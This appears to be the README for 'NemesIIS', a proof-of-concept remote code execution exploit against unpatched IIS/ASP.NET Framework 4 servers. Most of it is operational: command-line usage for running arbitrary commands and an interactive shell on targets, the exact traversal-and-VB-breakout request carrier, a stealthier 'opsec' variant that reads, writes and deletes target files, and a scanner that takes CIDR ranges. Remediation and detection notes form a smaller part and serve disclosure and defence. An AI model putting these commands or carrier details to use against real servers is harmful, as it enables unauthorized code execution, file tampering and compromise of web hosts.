# NemesIIS working PoC handoff

`nemesiis.py` is a stdlib-only Python PoC for CVE-2026-142748. Its default mode implements the full application-independent chain to the `default.aspx` present in the ASP.NET Framework WinSxS component. A custom application page, real cookieless session ID, writable web root, or detailed errors are not required.

The repository also includes a standalone exposure scanner (`nemesiis_scanner.py`) and an in-process interactive variant (`nemesiis-opsec.py`). All three scripts use only the Python 3 standard library.

## Repository contents

| File | Purpose |
|---|---|
| [`nemesiis.py`](nemesiis.py) | Main PoC with stock/default mode and known-page compatibility mode. |
| [`nemesiis_scanner.py`](nemesiis_scanner.py) | Standalone exposure scanner with a response-header execution check, multiple-target input, and JSON/CSV reports; no built-in shell or file-write operations. |
| [`nemesiis-opsec.py`](nemesiis-opsec.py) | Standalone stock-page interactive variant with CLR-based operations; uses its own embedded component corpus. |
| [`winsxs_list.txt`](winsxs_list.txt) | Default WinSxS `aspnet_webadmin` component corpus for `nemesiis.py` (amd64, ARM64, x86 revisions); optional external corpus for the scanner. |
| `IOCS.md` | Detection and incident-response guidance: network/host indicators, detection regexes, log locations, and PoC fingerprints. |
| `TEST-MATRIX.md` | Coverage matrix for modes, profiles, and error handling. |
| `notes.md` | Working research notes on the vulnerability and chain. |

## Exposure scanner

`nemesiis_scanner.py` fingerprints reachable hosts, then checks for execution using a randomized `X-Nemesiis` response-header value. Its injected code only sets that header and ends the response; it has no built-in command, shell, or file-write operation. The check still executes VB in the IIS worker and is intended for authorized testing.

```bash
# Check a single authorized lab host using the repository's current corpus.
python3 nemesiis_scanner.py http://10.211.55.13 --winsxs-list winsxs_list.txt

# Read an authorized target list and save detailed and summary reports.
python3 nemesiis_scanner.py --list targets.txt --winsxs-list winsxs_list.txt \
  --json results.json --csv results.csv

# Show all scanner options without sending requests.
python3 nemesiis_scanner.py --help
```

Targets can be URLs, hostnames, IP addresses, CIDRs, or IPv4 ranges, supplied as positional arguments, one per line through `--list`, or through standard input. Bare targets use HTTP by default; `--scheme` and `--port` control their URL construction. Explicit URLs retain their scheme and port; any page path is reduced to the website origin for scanning.

The scanner defaults to an embedded WinSxS corpus, 8/12/16 traversal depths, 10 concurrent targets, and a 12-second socket timeout. It does **not** automatically read the adjacent `winsxs_list.txt`: pass `--winsxs-list winsxs_list.txt` to use that file. Explicit `--winsxs-component` values take precedence over either corpus.

| Verdict | Meaning |
|---|---|
| `CONFIRMED_VULNERABLE` | The expected response-header value was returned, confirming VB execution. |
| `IN_SCOPE_UNCONFIRMED` | The execution check did not confirm the vulnerability; this is not proof that the host is patched. |
| `OUT_OF_SCOPE` | Fingerprinting did not identify IIS or ASP.NET Framework; hidden banners can affect this result. |
| `UNREACHABLE` | The initial connection failed. |
| `ERROR` | The target was rejected as an invalid HTTP(S) URL. |

JSON reports include fingerprint and probe evidence; CSV reports contain a flat summary. A completed scan exits with status `2` if any target is confirmed vulnerable and `0` otherwise. Argument errors can also return `2`, so inspect the report and diagnostics when using the scanner in automation. Unconfirmed results require a separate authenticated patch-state check.

## In-process interactive variant

`nemesiis-opsec.py` is a separate stock-page client with an interactive-only interface. Its built-in operations cover identity, working directory, directory listings, file reads/writes/deletion, and managed assembly execution. Unlike the main PoC, it has no known-page compatibility mode or `--winsxs-list` option; it carries an embedded corpus. The main PoC's options table below does not apply to this script.

```bash
# Inspect this variant's command-line options without sending requests.
python3 nemesiis-opsec.py --help

# Validate its built-in payload templates locally; no requests are sent.
python3 nemesiis-opsec.py --interactive --dry-run http://127.0.0.1
```

`--interactive` is required even with `--dry-run`. Dry-run validation checks template construction and carrier limits, not whether a server is vulnerable. This variant can modify target files and execute code; its name does not imply an absence of artifacts. IIS/proxy logs, ASP.NET compilation activity, dynamic assemblies, and requested file or network effects remain relevant to detection.

## Stock/default installation mode

```bash
# One-request, response-header verification. This is the default action.
./nemesiis.py http://10.211.55.13

# Verify the carrier, then return command output directly.
./nemesiis.py --cmd whoami http://10.211.55.13

# Verify the carrier, then start the response-body command loop.
./nemesiis.py --interactive http://10.211.55.13

# Send only one side-effecting request, without the header-oracle preflight.
./nemesiis.py --no-verify --cmd 'whoami>%TEMP%\nemcmd.txt' \
  http://10.211.55.13
```

The target in stock mode is the website origin, not a page URL. `--check` is optional because it is the default when no command mode is selected.

For `nemesiis.py`, the adjacent `winsxs_list.txt` is the authoritative default corpus and covers known amd64, ARM64, and x86 Framework revisions. Missing, empty, unreadable, invalid, and duplicate entries are handled deterministically: invalid corpora fail before requests, and duplicates are ignored. Add newly observed servicing revisions without changing code, supply another file with `--winsxs-list`, or bypass the corpus with one or more explicit `--winsxs-component NAME` arguments.

The search tests 8-, 12-, and 16-multidot physical-root profiles. For each profile, the path-info padding and promoted-parent count are derived automatically. Use repeatable `--multidots N` options for unusually deep physical site roots. Deterministic 404s move directly to the next profile; resets and managed 400/414/500-class failures are retried with a fresh compiler key up to `--retries N` times.

## Exact stock carrier

For the default eight-multidot profile, the request target is:

```text
/(X(A))/:<VB type-initializer breakout>/.../.../.../.../.../.../.../.../
Windows/WinSxS/<aspnet_webadmin>/default.aspx/<padding>/..?
\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x
```

The three stages have distinct jobs:

1. Legacy multi-dot traversal maps `FilePath` outside the web root and onto the stock WinSxS file.
2. The cookieless stale-query rewrite promotes `multidots + 6` backslash-parent segments into path info: all `FilePath` components plus the promoted `?` component. The padding is three characters per parent. `Request.Path` reduces to `/`, so request-path validation does not see the colon, while `Request.FilePath` retains the compiler-tainted component.
3. U+201D breaks out of VB's generated `#ExternalSource`, and U+2028 supplies line boundaries. `Shared Sub New` executes during `BuildManager.CreateInstanceFromVirtualPath`, before the subsequently fatal path-info normalization.

The default check places a randomized value in `X-Nemesiis` and ends the response. A matching header is direct evidence that code ran. Commands are supplied as `X-Cmd`, wrapped as `cmd /d /c (<command>) 2>&1`, and synchronously read through `WScript.Shell.Exec`; stdout and stderr for the complete command group are returned in the HTTP body before `Response.End`. This keeps command text and metacharacters out of the vulnerable path and removes the old segment-length limit. Every command randomizes the compiler identity.

The script issues raw HTTP/1.1 over a socket to preserve the literal query-transition and backslashes in the request target.

## Stock-mode preconditions

- The unpatched server has IIS and ASP.NET Framework 4 registered, including `aspnet_filter.dll`.
- The request reaches `System.Web` with runtime compilation and vulnerable legacy physical-path handling active. A site that does not specify a modern `httpRuntime targetFramework`, including the stock site, uses the relevant legacy behavior.
- The selected `aspnet_webadmin` WinSxS component exists. It is compressed DCS data rather than a normal application page, but lacks a language directive and is therefore compiled as VB.
- The stock component is compiled with the normal non-debug configuration; debug checksum pragmas can reject the filename before `#ExternalSource`.

The application does not need to configure cookieless sessions. `/(X(A))/` activates the installed native rewrite filter and does not need to contain a valid `(S(...))` session token.

## Known-page compatibility mode

The earlier Gadgets A+C carrier is retained when there is an identified VB-backed application endpoint:

```bash
./nemesiis.py --known-page --marker nemesiis.txt \
  http://10.211.55.13/mail/auth/logon.aspx

./nemesiis.py --known-page --cmd 'whoami>%TEMP%\nemcmd.txt' \
  http://10.211.55.13/mail/auth/logon.aspx

./nemesiis.py --known-page --interactive \
  http://10.211.55.13/mail/auth/logon.aspx
```

This mode maps `<long VB breakout>/..../REAL_PAGE.aspx` back to the known file. It requires a functioning runtime-compiled VB page, and its error-based output requires detailed exception responses. `--use-cookieless`, `--session-id`, `--app-root`, and `--component-length` apply only to this compatibility mode.

## Main PoC options

Run `./nemesiis.py --help` for the full list. The main flags:

| Flag | Purpose |
|---|---|
| `target` | Website origin (stock mode), or an existing VB endpoint with `--known-page`. |
| `--check` | Return a response-header marker. Default in stock mode when no action is given. |
| `--cmd CMD` | Execute a command via `cmd.exe /c` and return its output. |
| `--marker NAME` | Write an RCE marker file with this name in `%TEMP%`. |
| `--interactive` | Interactive command channel with returned stdout. |
| `--known-page` | Use the earlier application-dependent known-page carrier. |
| `--winsxs-component NAME` | WinSxS `aspnet_webadmin` directory to try in stock mode (repeatable). |
| `--winsxs-list PATH` | External stock-component corpus (default: `winsxs_list.txt`). |
| `--multidots N` | Stock physical-root traversal depth to try (repeatable). |
| `--retries N` | Retries per transient stock-carrier response (default: 3). |
| `--no-verify` | Skip oracle verification and auto-tuning; send one blind request. |
| `--use-cookieless` | Force the cookieless-token carrier. |
| `--app-root PATH` | IIS application path, needed only with `--use-cookieless`. |
| `--session-id ID` | Explicit cookieless session id. |
| `--component-length N` | Pin the decoded component length (default: auto). |
| `--timeout SECS` | Socket timeout (default: 10.0). |
| `--print-request` | Print the raw request target that is sent. |
| `--dry-run` | Build the request but do not send it. |

`--app-root`, `--session-id`, `--use-cookieless`, and `--component-length` apply only to `--known-page` mode.

## Affected versions and remediation

- **Affected:** Unpatched IIS servers with ASP.NET Framework 4.x registered, where `System.Web` runtime compilation and legacy physical-path handling are active (including the stock site and any site that does not pin a modern `httpRuntime targetFramework`). Spans amd64, ARM64, and x86 Framework revisions.
- **Patched:** The December 2026 cumulative update. Apply it to every affected host; this is the primary remediation.
- **Do not rely on `aspnet:UseLegacySuspiciousPhysicalPathCheck`** as a fix — it is the opt-*back* switch that restores the vulnerable behavior for compatibility. Leave it unset (hardened) on patched systems.
- **Interim mitigations** where patching is delayed: pin a modern `httpRuntime targetFramework` on each site, and deploy the WAF/network patterns in [`IOCS.md`](IOCS.md) to detect and block the carrier shape.

## Patch boundaries

The December fix independently hardens the suspicious physical-path suffix, HTTP line-pragmas, virtual-path extraction, and CodeDOM pragma filename. `aspnet:UseLegacySuspiciousPhysicalPathCheck` is the compatibility opt-back switch; hardened handling is the default after patching.

## Detection and IoCs

See [`IOCS.md`](IOCS.md) for network and host indicators, detection regexes, log-hunting locations, and PoC-specific fingerprints (e.g. the `X-Cmd`/`X-Nemesiis` headers and the `cmd /d /c (...) 2>&1` command shape). Note that the PoC randomizes its compiler identity and dummy procedure names per request, so signatures keyed on a fixed body will miss repeat runs.

Those header and child-process fingerprints are not shared by every script: the scanner uses `X-Nemesiis` without a shell, while `nemesiis-opsec.py` uses randomized header names and runs its built-ins inside the worker process. Include the shared request-carrier and compilation indicators when reviewing activity from these variants.

## Troubleshooting

- Stock check returns no `X-Nemesiis`: confirm patch state and add the exact `aspnet_webadmin` revision if it is not yet in `winsxs_list.txt`. A 404 generally means that candidate did not resolve.
- Corpus error before probing: restore/fix `winsxs_list.txt`, select another `--winsxs-list`, or pass explicit `--winsxs-component` values.
- HTTP 400: confirm ASP.NET 4 is registered and the request target reaches its native filter without proxy normalization.
- Command HTTP 200 with no body: the command completed but produced no console output, as expected for a redirected side effect.
- Command HTTP 500: the command payload did not reach its `Response.End`; inspect proxy normalization and try a fresh compiler key/profile.
- A repeated command has no effect: inspect the printed request and ensure the randomized dummy procedure name is changing.
- Known-page `BC30217` in `#ExternalChecksum`: compilation debug mode is enabled.
